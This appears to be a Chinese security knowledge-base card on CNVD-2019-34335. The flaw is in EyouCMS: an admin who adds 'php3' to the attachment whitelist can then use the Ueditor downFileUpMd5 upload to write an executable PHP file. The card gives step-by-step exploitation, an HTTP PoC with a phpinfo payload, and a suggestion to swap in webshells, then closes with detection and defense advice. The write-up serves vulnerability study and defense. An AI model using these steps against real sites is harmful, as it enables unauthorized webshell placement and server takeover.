---
id: web-generic-file-upload-eyoucms-ueditor-downfileupmd5-php3
title: EyouCMS 后台 Ueditor downFileUpMd5 分片上传按 name 落盘：附件设置允许 php3 后写 PHP 文件 getshell（CNVD-2019-34335）
type: scenario
domain: web
path: web/generic/file-upload
technique: eyoucms-ueditor-downfileupmd5-configurable-extension-upload
tags:
- eyoucms
- ueditor
- php
- file-upload
- webshell
- cms
- authenticated
- cnvd-2019-34335
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1247
  verified_at: '2026-12-14T12:00:34+08:00'
  notes: 已对照原文核对：downFileUpMd5 从 $_REQUEST 取 name/type/size、basic.file_type 可配置白名单 in_array 校验、.part 写入与两次 rename、返回 url/path 均与源码截图一致；修正 explode 分隔符为 ','（按原文 1046 行截图）、rename 条件为 !$chunks || $chunk == $chunks-1（按 1174 行截图）、删除未证实的追加模式描述；未在真实环境复现（需后台权限并配置 .php3 解析）。
url: /docs/web/generic/file-upload/web-generic-file-upload-eyoucms-ueditor-downfileupmd5-php3/
draft: false
kb_aliases:
- CNVD-2019-34335
- eyoucms 后台 getshell
- downFileUpMd5 任意文件写入
- Ueditor 分片上传写 webshell
- 附件设置添加 php3
- basic-file_type 可配置后缀
---

## 一句话结论

EyouCMS 后台“基本信息 → 附件设置”的允许上传类型列表可编辑；把 `php3` 加入后，Ueditor 的 `downFileUpMd5` 分片上传接口从 GET 参数 `name` 取最终文件名、把请求体写入 `{$filePath}.part` 再 rename 成目标文件，后缀校验只比对这份可配置列表，因此后台用户可写入 `.php3` 文件并访问执行（CNVD-2019-34335）。

## 原理

- 入口为 `app/admin/controller/Ueditor.php` 的 `downFileUpMd5()`：从 `$_REQUEST` 取 `name`、`type`、`size` 等参数，`$fileName = $_REQUEST['name']`，最终文件名与后缀直接来自客户端。
- 后缀白名单来自 `tpCache('config', 'basic-file_type')`——即后台“基本信息 → 附件设置”里可编辑的允许上传类型列表（如 `jpg|jpeg|png|gif|bmp|...`，后台表单用竖线分隔），代码中 `explode(',', $file_type)` 拆成数组后 `in_array($file_ext, $file_type_arr)` 校验。管理员把 `php3` 追加进列表后，校验即通过。
- 写入过程：打开 `{$filePath}.part`，循环 `fread(php://input, 4096)` → `fwrite` 写入请求体；完成后当 `!$chunks || $chunk == $chunks - 1`（非分片上传或最后一片）时先 `rename("{$filePath}.part", $filePath)` 再 `rename($filePath, $UploadPath)` 落到正式目录，返回 JSON（含 `url`、`path`、`id` 等）。
- 落盘目录为 `uploads/allimg/<日期>/<md5 名>.php3`；Web 服务器若把 `.php3` 交给 PHP 解析（Apache 常见配置），访问返回的 URL 即执行。
- 为什么成立：安全边界完全依赖“可配置的后缀白名单”，而该白名单本身就是后台可写配置；把可执行后缀加入白名单后，上传接口按 `name` 落盘就变成任意后缀写入。需要后台权限（或已接管后台）。

## 触发条件

- 能登录后台并修改“基本信息 → 附件设置”的允许上传类型（管理员权限）。
- `login.php?m=admin&c=Ueditor&a=downFileUpMd5` 接口可达，且会话有效。
- Web 服务器把 `.php3`（或所选可执行后缀）交给 PHP 解析，上传目录可写。

## 利用步骤

1. 登录后台，进入“基本信息 → 附件设置”，在允许上传的图片/软件等类型列表中追加 `php3` 并保存（写入 `basic-file_type` 配置）。
2. 构造请求：`GET /login.php?m=admin&c=Ueditor&a=downFileUpMd5&lang=cn&name=<任意名>.php3&type=application/x-zip-compressed&size=1`，带后台 Cookie，请求体为要写入的 PHP 代码（如 `<?php phpinfo();?>`），`Content-Length` 与请求体一致。
3. 服务端写入 `uploads/allimg/<日期>/<md5>.php3`，响应 JSON 返回 `url`/`path`。
4. 浏览器访问该 URL，PHP 代码执行；可换成一句话/冰蝎等 webshell 载荷。

## PoC

```http
GET /login.php?m=admin&c=Ueditor&a=downFileUpMd5&lang=cn&name=shell.php3&type=application/x-zip-compressed&size=1 HTTP/1.1
Host: target
Cookie: PHPSESSID=<后台会话>; admin_lang=cn; home_lang=cn
Content-Length: 18

<?php phpinfo();?>
```

```json
{"state":"SUCCESS","url":"\/uploads\/allimg\/20190911\/474e58a9f7beb8a1b6b3xxxxxxxx.php3","path":"\/uploads\/allimg\/20190911\/474e58a9f7beb8a1b6b3xxxxxxxx.php3"}
```

访问返回的 `url` 即可看到 PHP 执行结果。

## 变体与关联

- 同类“后台可配置后缀白名单 + UEditor 附件上传”场景见 [[web-generic-file-upload-bosscms-ueditor-upload-extension-code-php]]：产品、接口（uploadfile 与 downFileUpMd5）、鉴权要求与落盘路径均不同。
- 同产品前台入口见 [[web-generic-file-upload-eyoucms-uploadify-preview-data-uri-subtype-php]]（uploadify preview 的 MIME 子类型当后缀），本卡为后台 Ueditor 分片上传入口。
- 变体：`php`、`php5`、`phtml` 等可执行后缀视目标解析配置；`name` 参数是否可携带路径穿越原文未验证，勿直接假定。

## 检测与防御

- 检测：后台附件设置被加入 `.php3`/`.php` 等可执行后缀；`downFileUpMd5` 请求的 `name` 参数含可执行后缀；`uploads/` 目录出现 PHP 文件。
- 防御：可执行后缀不得作为后台可配置项；上传接口在服务端固定类型白名单并重命名去后缀；上传目录禁止 PHP 解析；对后台配置变更做审计与告警。
